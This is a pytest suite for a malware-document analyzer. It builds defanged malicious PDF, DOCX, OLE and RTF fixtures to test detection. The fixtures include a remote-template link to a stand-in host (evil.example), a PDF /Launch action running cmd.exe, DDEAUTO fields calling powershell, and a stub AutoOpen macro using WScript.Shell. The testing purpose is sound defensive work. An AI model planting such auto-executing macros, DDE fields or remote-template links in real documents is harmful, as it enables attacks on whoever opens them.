"""
Tests for the dependency-free document inspector (PDF / OOXML / OLE / RTF).

The fixtures are built in ``tmp_path`` so no real document ever leaves the lab,
and the suite pins the §2.5 contract: document structural features are hints,
never a stand-alone verdict.
"""

import zipfile
from pathlib import Path

from corebytes.analysis.static.document_analyzer import DocumentAnalyzer
from corebytes.config.constants import OLE_MAGIC


def _write(path: Path, data: bytes) -> Path:
    """Write bytes to a path and return it."""
    path.write_bytes(data)
    return path


def _make_docx(
    path: Path,
    with_macro: bool = False,
    external: bool = False,
    dde: bool = False,
) -> Path:
    """Build a minimal OOXML package with optional macro/link/DDE markers."""
    document = b"<w:document><w:body/></w:document>"
    if dde:
        document = b"<w:document><w:fldSimple>DDEAUTO c:\\\\windows cmd</w:fldSimple></w:document>"
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("word/document.xml", document)
        if with_macro:
            zf.writestr("word/vbaProject.bin", b"\x00macro\x00")
        if external:
            zf.writestr(
                "word/_rels/settings.xml.rels",
                '<Relationships><Relationship Id="r1" '
                'Type="http://schemas.openxmlformats.org/officeDocument/2006/'
                'relationships/attachedTemplate" '
                'Target="http://evil.example/template.dotm" '
                'TargetMode="External"/></Relationships>',
            )
    return path


class TestDetectFormat:
    """Format sniffing from the leading bytes."""

    def test_detects_pdf_even_with_leading_bytes(self, tmp_path):
        """A PDF header a few bytes in is still recognised."""
        analyzer = DocumentAnalyzer()
        pdf = _write(tmp_path / "a.pdf", b"\xef\xbb\xbf%PDF-1.7\n%%EOF")
        assert analyzer.detect_format(pdf) == "pdf"

    def test_detects_ooxml(self, tmp_path):
        """A ZIP with Office parts is an OOXML document."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "a.docx")
        assert analyzer.detect_format(docx) == "ooxml"

    def test_plain_zip_is_not_a_document(self, tmp_path):
        """A ZIP without Office parts is not treated as a document."""
        analyzer = DocumentAnalyzer()
        z = tmp_path / "a.zip"
        with zipfile.ZipFile(z, "w") as zf:
            zf.writestr("hello.txt", "hi")
        assert analyzer.detect_format(z) is None

    def test_detects_ole_and_rtf(self, tmp_path):
        """Legacy OLE magic and the RTF header are recognised."""
        analyzer = DocumentAnalyzer()
        ole = _write(tmp_path / "a.doc", OLE_MAGIC + b"\x00" * 32)
        rtf = _write(tmp_path / "a.rtf", b"{\\rtf1 hello}")
        assert analyzer.detect_format(ole) == "ole"
        assert analyzer.detect_format(rtf) == "rtf"

    def test_non_document_returns_none(self, tmp_path):
        """A plain text file is not a document (fail closed upstream)."""
        analyzer = DocumentAnalyzer()
        txt = _write(tmp_path / "a.txt", b"just some text\n")
        assert analyzer.detect_format(txt) is None


class TestPdf:
    """PDF structural scan and IoC extraction."""

    def test_surfaces_actions_and_url(self, tmp_path):
        """Auto-action, embedded JS, launch and a carried URL are surfaced."""
        analyzer = DocumentAnalyzer()
        pdf = _write(
            tmp_path / "m.pdf",
            b"%PDF-1.7\n1 0 obj<</OpenAction<</S /JavaScript "
            b"/JS (app.alert\\(1\\))>>>>endobj\n"
            b"2 0 obj<</Launch<</F (cmd.exe)>>>>endobj\n"
            b"3 0 obj<</URI (http://evil.example/c2)>>endobj\n%%EOF",
        )
        result = analyzer.analyze(pdf)
        markers = {m for m, _ in result["features"]}
        assert "/OpenAction" in markers
        assert "/JavaScript" in markers
        assert "/Launch" in markers
        # The carried C2 URL/host is surfaced as an IoC (the extractor may keep
        # the PDF string's closing paren; the host is what matters here).
        assert any("evil.example/c2" in u for u in result["iocs"].urls)
        assert "evil.example" in result["iocs"].domains

    def test_objstm_note(self, tmp_path):
        """Object streams produce an honest 'content may be hidden' note."""
        analyzer = DocumentAnalyzer()
        pdf = _write(
            tmp_path / "o.pdf", b"%PDF-1.7\n4 0 obj<</Type /ObjStm>>endobj\n%%EOF"
        )
        result = analyzer.analyze(pdf)
        assert any("hidden" in n for n in result["notes"])

    def test_benign_pdf_has_no_features(self, tmp_path):
        """A plain PDF yields no suspicious features."""
        analyzer = DocumentAnalyzer()
        pdf = _write(
            tmp_path / "b.pdf", b"%PDF-1.7\n1 0 obj<</Type /Catalog>>endobj\n%%EOF"
        )
        result = analyzer.analyze(pdf)
        assert result["features"] == []


class TestOoxml:
    """OOXML macro / remote-link / DDE detection."""

    def test_macro_detected(self, tmp_path):
        """A vbaProject.bin member is reported as VBA macros."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "m.docx", with_macro=True)
        result = analyzer.analyze(docx)
        assert any(m == "VBA macros" for m, _ in result["features"])

    def test_external_target_and_dde(self, tmp_path):
        """A remote template link and a DDE field are surfaced."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "x.docx", external=True, dde=True)
        result = analyzer.analyze(docx)
        markers = {m for m, _ in result["features"]}
        assert "remote link" in markers
        assert "DDE field" in markers

    def test_clean_docx(self, tmp_path):
        """A plain document has no macro/link/DDE features."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "c.docx")
        result = analyzer.analyze(docx)
        assert result["features"] == []


class TestOleRtf:
    """Legacy OLE and RTF marker scans."""

    def test_ole_macro_low_confidence(self, tmp_path):
        """
        An OLE file whose VBA cannot be decompiled (here a hand-built fake that
        oletools rejects) still surfaces a low-confidence macro hint plus a
        degradation note, and is not falsely flagged malicious.
        """
        analyzer = DocumentAnalyzer()
        ole = _write(tmp_path / "m.doc", OLE_MAGIC + b"\x00_VBA_PROJECT\x00Macros\x00")
        result = analyzer.analyze(ole)
        assert any("macros" in reason.lower() for _, reason in result["features"])
        assert result["notes"]  # decompilation-failed / oletools-missing note
        assert result["malicious"] is False

    def test_rtf_objdata(self, tmp_path):
        """An RTF \\objdata marker is surfaced as an embedded-object vector."""
        analyzer = DocumentAnalyzer()
        rtf = _write(
            tmp_path / "m.rtf", b"{\\rtf1 \\object\\objemb\\objdata 0105000002}"
        )
        result = analyzer.analyze(rtf)
        assert any("obj" in m for m, _ in result["features"])


class TestPanels:
    """Engine-facing panel rendering."""

    def test_panel_for_document(self, tmp_path):
        """A recognised document renders exactly one engine-style panel."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "m.docx", with_macro=True)
        panels = analyzer.finding_panels(analyzer.analyze(docx))
        assert len(panels) == 1 and isinstance(panels[0], list)
        assert "Document:" in panels[0][0]
        assert "VBA macros" in panels[0][0]

    def test_no_panel_for_non_document(self, tmp_path):
        """A non-document yields no panel."""
        analyzer = DocumentAnalyzer()
        txt = _write(tmp_path / "a.txt", b"nope")
        assert analyzer.finding_panels(analyzer.analyze(txt)) == []


class _FakeVBAParser:
    """
    Stand-in for ``oletools.olevba.VBA_Parser`` that returns fixed decompiled
    macro source, so the olevba integration (extract -> scan -> indicators) is
    tested deterministically without a real compiled vbaProject.bin.
    """

    source = (
        "Sub AutoOpen()\n"
        '  CreateObject("WScript.Shell").Run "powershell -enc AAAA", 0\n'
        "End Sub\n"
    )

    def __init__(self, path):
        self._path = path

    def detect_vba_macros(self):
        return True

    def extract_macros(self):
        yield ("f", "s", "mod.bas", self.source)

    def close(self):
        pass


class _BenignVBAParser(_FakeVBAParser):
    """Same shape, but harmless macro source (no execution indicator)."""

    source = 'Sub AutoOpen()\n  MsgBox "hello"\nEnd Sub\n'


class TestExecutionIndicators:
    """
    The narrow, high-confidence verdict exception: a document is flagged
    malicious only on an execution indicator (powershell/cmd/WScript.Shell)
    found in actionable context - a decompiled macro, a DDE field or a PDF
    launch/JS action. Structural hints alone never flip it (CLAUDE.md §2.5).
    """

    def test_pdf_launch_with_command_is_malicious(self, tmp_path):
        """A /Launch action that runs cmd.exe flips the PDF to malicious."""
        pdf = _write(
            tmp_path / "l.pdf",
            b"%PDF-1.7\n1 0 obj<</OpenAction 2 0 R>>endobj\n"
            b"2 0 obj<</S /Launch /Win <</F (cmd.exe) /P (/c calc)>>>>endobj\n%%EOF",
        )
        result = DocumentAnalyzer().analyze(pdf)
        assert result["malicious"] is True
        assert "cmd.exe" in result["indicators"]

    def test_pdf_mentions_tool_without_action_is_not_malicious(self, tmp_path):
        """
        The precision gate: a PDF whose body merely mentions "powershell" but
        carries no launch/JS/auto-exec action is NOT flagged.
        """
        pdf = _write(
            tmp_path / "doc.pdf",
            b"%PDF-1.7\n1 0 obj<</Type /Catalog>>endobj\n"
            b"3 0 obj<</Length 40>>stream\nTutorial: using powershell safely\n"
            b"endstream endobj\n%%EOF",
        )
        result = DocumentAnalyzer().analyze(pdf)
        assert result["malicious"] is False
        assert result["indicators"] == []

    def test_ooxml_dde_with_command_is_malicious(self, tmp_path):
        """A DDEAUTO field carrying powershell flips the document to malicious."""
        path = tmp_path / "dde.docx"
        with zipfile.ZipFile(path, "w") as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr(
                "word/document.xml",
                "<w:document><w:fldSimple w:instr=' DDEAUTO "
                'c:\\\\windows\\\\system32\\\\cmd.exe "/c powershell -enc AA" \'/>'
                "</w:document>",
            )
        result = DocumentAnalyzer().analyze(path)
        assert result["malicious"] is True
        assert "powershell" in result["indicators"]

    def test_ooxml_macro_execution_indicator_is_malicious(self, tmp_path, monkeypatch):
        """
        A decompiled macro that spawns powershell via WScript.Shell is malicious.
        The olevba parser is stubbed so the extract->scan->flag chain is tested
        without a real compiled macro.
        """
        monkeypatch.setattr("oletools.olevba.VBA_Parser", _FakeVBAParser)
        path = _make_docx(tmp_path / "m.docm", with_macro=True)
        result = DocumentAnalyzer().analyze(path)
        assert result["malicious"] is True
        assert "powershell" in result["indicators"]

    def test_ooxml_benign_macro_is_not_malicious(self, tmp_path, monkeypatch):
        """A macro with no execution indicator stays a structural hint only."""
        monkeypatch.setattr("oletools.olevba.VBA_Parser", _BenignVBAParser)
        path = _make_docx(tmp_path / "b.docm", with_macro=True)
        result = DocumentAnalyzer().analyze(path)
        assert result["malicious"] is False
        assert result["indicators"] == []
        # The structural macro hint is still reported.
        assert any(marker == "VBA macros" for marker, _ in result["features"])

    def test_oletools_missing_degrades_with_a_note(self, tmp_path, monkeypatch):
        """
        Without oletools, the macro is not decompiled: the analyzer records a
        note and does not crash or falsely flag the file.
        """
        import sys

        monkeypatch.setitem(sys.modules, "oletools.olevba", None)
        path = _make_docx(tmp_path / "n.docm", with_macro=True)
        result = DocumentAnalyzer().analyze(path)
        assert result["malicious"] is False
        assert any("oletools" in note for note in result["notes"])

    def test_benign_pdf_is_not_malicious(self, tmp_path):
        """A plain PDF has no indicators and is not malicious."""
        pdf = _write(
            tmp_path / "ok.pdf", b"%PDF-1.7\n1 0 obj<</Type /Catalog>>endobj\n%%EOF"
        )
        result = DocumentAnalyzer().analyze(pdf)
        assert result["malicious"] is False

    def test_malicious_panel_is_labelled(self, tmp_path):
        """The finding panel marks a malicious document, not a mere hint."""
        pdf = _write(
            tmp_path / "l.pdf",
            b"%PDF-1.7\n1 0 obj<</OpenAction 2 0 R>>endobj\n"
            b"2 0 obj<</S /Launch /Win <</F (cmd.exe)>>>>endobj\n%%EOF",
        )
        analyzer = DocumentAnalyzer()
        panels = analyzer.finding_panels(analyzer.analyze(pdf))
        assert "MALICIOUS" in panels[0][0]
        assert "cmd.exe" in panels[0][0]
